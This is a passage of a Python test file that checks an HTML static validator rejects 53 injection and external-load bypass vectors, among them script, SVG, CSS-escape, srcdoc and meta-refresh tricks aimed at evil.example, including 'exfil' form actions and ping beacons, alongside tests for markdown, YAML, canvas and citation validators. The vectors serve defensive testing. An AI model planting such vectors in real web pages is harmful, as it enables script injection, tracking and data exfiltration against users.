            ("img_srcset_2nd_remote", base_html.replace("</body>", '<img srcset="data:image/gif;base64,AA 1x, https://evil.example/hi.png 2x"></body>')),
            ("svg_image_href", base_html.replace("</body>", '<svg><image href="https://evil.example/a.svg"/></svg></body>')),
            ("svg_use_xlink_href", base_html.replace("</body>", '<svg><use xlink:href="https://evil.example/s.svg#x"/></svg></body>')),
            ("base_href_remote", base_html.replace("<head>", '<head><base href="https://evil.example/">')),
            ("meta_refresh_remote", base_html.replace("<head>", '<head><meta http-equiv="refresh" content="0;url=https://evil.example/">')),
            ("js_xhr_open_remote", base_html.replace("</body>", '<script>var x = new XMLHttpRequest(); x.open("GET", "/x");</script></body>')),
            ("js_sendbeacon_remote", base_html.replace("</body>", '<script>navigator.sendBeacon("/log", "1");</script></body>')),
            ("js_indirect_fetch", base_html.replace("</body>", '<script>var u = "/a"; fetch(u);</script></body>')),
            ("js_new_image_src", base_html.replace("</body>", '<script>var im = new Image(); im.src = "/p.gif";</script></body>')),
            ("anchor_javascript_href", base_html.replace("</body>", '<a href="javascript:alert(1)">x</a></body>')),
            ("inline_onerror_handler", base_html.replace("</body>", '<div onclick="alert(1)">x</div></body>')),
            # 17 R2 bypass vectors (T5-UI-R2-03)
            ("object_data_text_html", base_html.replace("</body>", '<object data="data:text/html,<script>alert(1)</script>"></object></body>')),
            ("object_data_javascript", base_html.replace("</body>", '<object data="javascript:alert(1)"></object></body>')),
            ("iframe_srcdoc_remote_script", base_html.replace("</body>", '<iframe srcdoc="<script src=\'https://evil.example/x.js\'></script>"></iframe></body>')),
            ("iframe_src_data_svg", base_html.replace("</body>", '<iframe src="data:image/svg+xml,<svg onload=alert(1)/>"></iframe></body>')),
            ("embed_src_data_svg", base_html.replace("</body>", '<embed src="data:image/svg+xml,<svg onload=alert(1)/>"></body>')),
            ("input_image_src_remote", base_html.replace("</body>", '<input type="image" src="https://evil.example/btn.png"></body>')),
            ("video_poster_remote", base_html.replace("</body>", '<video poster="https://evil.example/poster.jpg"></video></body>')),
            ("track_src_remote", base_html.replace("</body>", '<video><track src="https://evil.example/sub.vtt"></video></body>')),
            ("form_action_remote", base_html.replace("</body>", '<form action="https://evil.example/exfil"></form></body>')),
            ("button_formaction_remote", base_html.replace("</body>", '<button formaction="https://evil.example/exfil">go</button></body>')),
            ("anchor_ping_remote", base_html.replace("</body>", '<a href="#top" ping="https://evil.example/ping">go</a></body>')),
            ("css_import_comment_bypass", base_html.replace("</head>", '<style>@import/**/"https://evil.example/a.css";</style></head>')),
            ("css_image_set_string_url", base_html.replace("</head>", '<style>.x { background-image: image-set("https://evil.example/a.png" 1x); }</style></head>')),
            ("inline_style_image_set", base_html.replace("</body>", '<div style="background-image:image-set(\'https://evil.example/a.png\' 1x)"></div></body>')),
            ("input_formaction_remote", base_html.replace("</body>", '<input type="submit" formaction="https://evil.example/exfil"></body>')),
            ("area_ping_remote", base_html.replace("</body>", '<map><area href="#top" ping="https://evil.example/ping"></map></body>')),
            ("iframe_srcdoc_entity_encoded", base_html.replace("</body>", '<iframe srcdoc="&lt;script src=&quot;https://evil.example/x.js&quot;&gt;&lt;/script&gt;"></iframe></body>')),
            # 24 R3 bypass vectors (T5-UI-R3-02): html.escape nested srcdoc depths 2..4 + 11 live-confirmed vectors
            ("srcdoc_nested_depth2_img", base_html.replace("</body>", _nest_srcdoc('<img src="https://evil.example/d2.png">', 2) + "</body>")),
            ("srcdoc_nested_depth2_script", base_html.replace("</body>", _nest_srcdoc('<script src="https://evil.example/d2.js"></script>', 2) + "</body>")),
            ("srcdoc_nested_depth3_img", base_html.replace("</body>", _nest_srcdoc('<img src="https://evil.example/d3.png">', 3) + "</body>")),
            ("srcdoc_nested_depth4_limit", base_html.replace("</body>", _nest_srcdoc("<p>too deep</p>", 4) + "</body>")),
            ("svg_script_href", base_html.replace("</body>", '<svg><script href="https://evil.example/svg_href.js"/></svg></body>')),
            ("svg_script_xlink_href", base_html.replace("</body>", '<svg><script xlink:href="https://evil.example/svg_xlink.js"/></svg></body>')),
            ("meta_refresh_no_url_kw", base_html.replace("<head>", '<head><meta http-equiv="refresh" content="0; https://evil.example/refresh_no_kw">')),
            ("meta_refresh_js", base_html.replace("<head>", '<head><meta http-equiv="refresh" content="0;url=javascript:alert(1)">')),
            ("meta_refresh_data_html", base_html.replace("<head>", '<head><meta http-equiv="refresh" content="0;url=data:text/html,<script>alert(1)</script>">')),
            ("link_imagesrcset_remote", base_html.replace("<head>", '<head><link rel="preload" as="image" imagesrcset="https://evil.example/hero.png 1x">')),
            ("body_background_remote", base_html.replace("<body", '<body background="https://evil.example/body_bg.png"', 1)),
            ("table_background_remote", base_html.replace("</body>", '<table background="https://evil.example/tbl_bg.png"></table></body>')),
            ("td_background_remote", base_html.replace("</body>", '<table><tr><td background="https://evil.example/td_bg.png"></td></tr></table></body>')),
            ("css_escape_import_hex", base_html.replace("</head>", '<style>@\\69 mport "https://evil.example/esc_import.css";</style></head>')),
            ("css_escape_import_bs", base_html.replace("</head>", '<style>@i\\mport "https://evil.example/esc_bs.css";</style></head>')),
            ("css_escape_url_func", base_html.replace("</head>", '<style>.x { background: u\\72 l("https://evil.example/esc_url.png"); }</style></head>')),
            ("css_escape_url_scheme", base_html.replace("</head>", '<style>.x { background: url("h\\74 tps://evil.example/esc_scheme.png"); }</style></head>')),
            ("inline_style_css_escape", base_html.replace("</body>", '<div style="background:u\\72 l(\'h\\74 tps://evil.example/in_esc.png\')"></div></body>')),
            ("iframe_src_xhtml", base_html.replace("</body>", '<iframe src="data:application/xhtml+xml,<html xmlns=\'http://www.w3.org/1999/xhtml\'><script>alert(1)</script></html>"></iframe></body>')),
            ("object_data_xhtml", base_html.replace("</body>", '<object data="data:application/xhtml+xml,<html/>"></object></body>')),
            ("embed_src_xhtml", base_html.replace("</body>", '<embed src="data:application/xhtml+xml,<html/>"></body>')),
            ("js_new_worker", base_html.replace("</body>", '<script>var w = new Worker("/w.js");</script></body>')),
            ("js_new_shared_worker", base_html.replace("</body>", '<script>var sw = new SharedWorker("/sw.js");</script></body>')),
            ("js_service_worker_register", base_html.replace("</body>", '<script>navigator.serviceWorker.register("/sw.js");</script></body>')),
        ]
        self.assertEqual(len(bypasses), 53)
        for name, mutated in bypasses:
            self.assertNotEqual(mutated, base_html, f"Zero-CDN bypass mutation {name!r} was a no-op!")
            ok_b, _ = check_zero_cdn_static(parse_html_artifact(mutated.encode("utf-8")))
            self.assertFalse(ok_b, f"Zero-CDN/handler bypass {name!r} escaped check_zero_cdn_static")

        # Benign html.escape-encoded nested <iframe srcdoc> depths 1..3 MUST pass, and <title> entities MUST be preserved
        for benign_depth in (1, 2, 3):
            benign_doc = base_html.replace("</body>", _nest_srcdoc("<p>Safe nested content</p>", benign_depth) + "</body>")
            ok_bn, errs_bn = check_zero_cdn_static(parse_html_artifact(benign_doc.encode("utf-8")))
            self.assertTrue(ok_bn, f"Benign nested srcdoc depth {benign_depth} falsely rejected: {errs_bn}")

        title_art = parse_html_artifact(
            b"<!DOCTYPE html><html><head><title>A &amp; B &#8212; C</title></head><body></body></html>"
        )
        self.assertEqual(title_art.title, "A & B \u2014 C")

        # 3) markdown_validator rejects even-backslash table pipe & even-backslash numeric tags, accepts escaped \#2026
        ok_p, _, _ = validate_obsidian_markdown("| A | B |\n|---|---|\n| [[Page\\\\|Alias]] | x |\n")
        self.assertFalse(ok_p)
        ok_2bs, _, _ = validate_obsidian_markdown("Literal \\\\#2026\n")
        self.assertFalse(ok_2bs, "Even-backslash numeric tag \\\\#2026 escaped validate_obsidian_markdown")
        ok_h, errs_h, _ = validate_obsidian_markdown("Year \\#2026 escaped cleanly.\n")
        self.assertTrue(ok_h, errs_h)

        # 4) yaml_validator accepts \b/\f & interior "---" in Wiki mode while rejecting "---" in SKILL.md mode
        wiki_with_dash_ctrl = (
            '---\n'
            'title: "A --- B \\b\\f"\n'
            'slug: "a-b"\n'
            'type: reframing\n'
            'epistemic_status: provisional\n'
            'domain: "Test"\n'
            'lenses:\n'
            '  - L1-semiotic\n'
            'sources: []\n'
            'created: 2026-11-28\n'
            'updated: 2026-11-28\n'
            'tags:\n'
            '  - dialectica\n'
            '---\n'
        )
        ok_wf, errs_wf, parsed_wf = validate_wiki_frontmatter(wiki_with_dash_ctrl, require_dialectica_tag=True)
        self.assertTrue(ok_wf, errs_wf)
        self.assertEqual(parsed_wf["title"], "A --- B \b\f")
        with self.assertRaises(StrictYamlError):
            extract_frontmatter(wiki_with_dash_ctrl.encode("utf-8"), reject_interior_triple_dash=True)

        # 5) canvas_validator rejects child overflowing group, self-loop, and M18 literal \n
        overflow_cv = {
            "nodes": [
                {"id": "0000000000000001", "type": "group", "x": 0, "y": 0, "width": 500, "height": 300, "label": "G"},
                {"id": "0000000000000002", "type": "text", "x": 100, "y": 60, "width": 460, "height": 180, "text": "溢出的思辨卡片"},
            ],
            "edges": [],
        }
        self.assertFalse(validate_json_canvas_1_0(json.dumps(overflow_cv, ensure_ascii=False))[0])

        selfloop_cv = {
            "nodes": [{"id": "0000000000000002", "type": "text", "x": 0, "y": 0, "width": 460, "height": 180, "text": "思辨卡片"}],
            "edges": [{"id": "00000000000000e1", "fromNode": "0000000000000002", "toNode": "0000000000000002"}],
        }
        self.assertFalse(validate_json_canvas_1_0(json.dumps(selfloop_cv, ensure_ascii=False))[0])

        # 6) browser_harness._parse_rgba parses CSS Color 4 percentage RGB
        r, g, b, a = _parse_rgba("rgb(100% 50% 0% / 50%)")
        self.assertAlmostEqual(r, 255.0, places=2)
        self.assertAlmostEqual(g, 127.5, places=2)
        self.assertAlmostEqual(b, 0.0, places=2)
        self.assertAlmostEqual(a, 0.5, places=2)

    def test_t5_ui_11_demo_citation_consistency_and_engine_parity(self) -> None:
        """T5-UI-11: Demo citation harmonization, Template<->Demo exact engine parity, node --check & mirror SHA-256."""
        tpl_bytes = self.paths.template_html.read_bytes()
        demo_bytes = self.paths.demo_html.read_bytes()

        ok_par, errs_par = check_template_demo_engine_parity(tpl_bytes, demo_bytes)
        self.assertTrue(ok_par, f"Template<->Demo engine parity broken: {errs_par}")

        for label, raw in (("template", tpl_bytes), ("demo", demo_bytes)):
            ok_js, errs_js = check_inline_js_node(parse_html_artifact(raw))
            self.assertTrue(ok_js, f"node --check failed on {label}: {errs_js}")

        demo_data = parse_embedded_dialectica_data(parse_html_artifact(demo_bytes))
        anns_by_id = {
            ann["id"]: ann
            for c in demo_data["cases"]
            for ann in c.get("annotations", [])
        }

        # Verify harmonized citations in ai-ann-06, ai-ann-08, mf-ann-08, af-ann-07
        ai06_works = [s["work"] for s in anns_by_id["ai-ann-06"]["sources"]]
        self.assertTrue(
            any("EMNLP 2024; arXiv:2305.19118" in w for w in ai06_works),
            f"ai-ann-06 missing EMNLP 2024 venue: {ai06_works}",
        )
        for ann_id in ("ai-ann-08", "mf-ann-08", "af-ann-07"):
            lacan = [s for s in anns_by_id[ann_id]["sources"] if "Lacan" in s.get("author", "")]
            self.assertTrue(lacan, f"{ann_id} missing Lacan source")
            self.assertEqual(lacan[0]["year"], "2007", f"{ann_id} Lacan year != 2007")
        luhmann = [s for s in anns_by_id["ai-ann-08"]["sources"] if "Luhmann" in s.get("author", "")]
        self.assertTrue(luhmann)
        self.assertEqual(luhmann[0]["year"], "1969", "ai-ann-08 Luhmann year != 1969")

        # Verify physical mirror parity (14/14 SHA-256, non-symlink, distinct inodes)
        ok_m, errs_m, _ = validate_physical_mirror(
            self.paths.skill_root,
            self.paths.mirror_root,
            check_ancestors_under=self.paths.root,
        )
        self.assertTrue(ok_m, f"Physical mirror parity failed: {errs_m}")


if __name__ == "__main__":
    unittest.main()
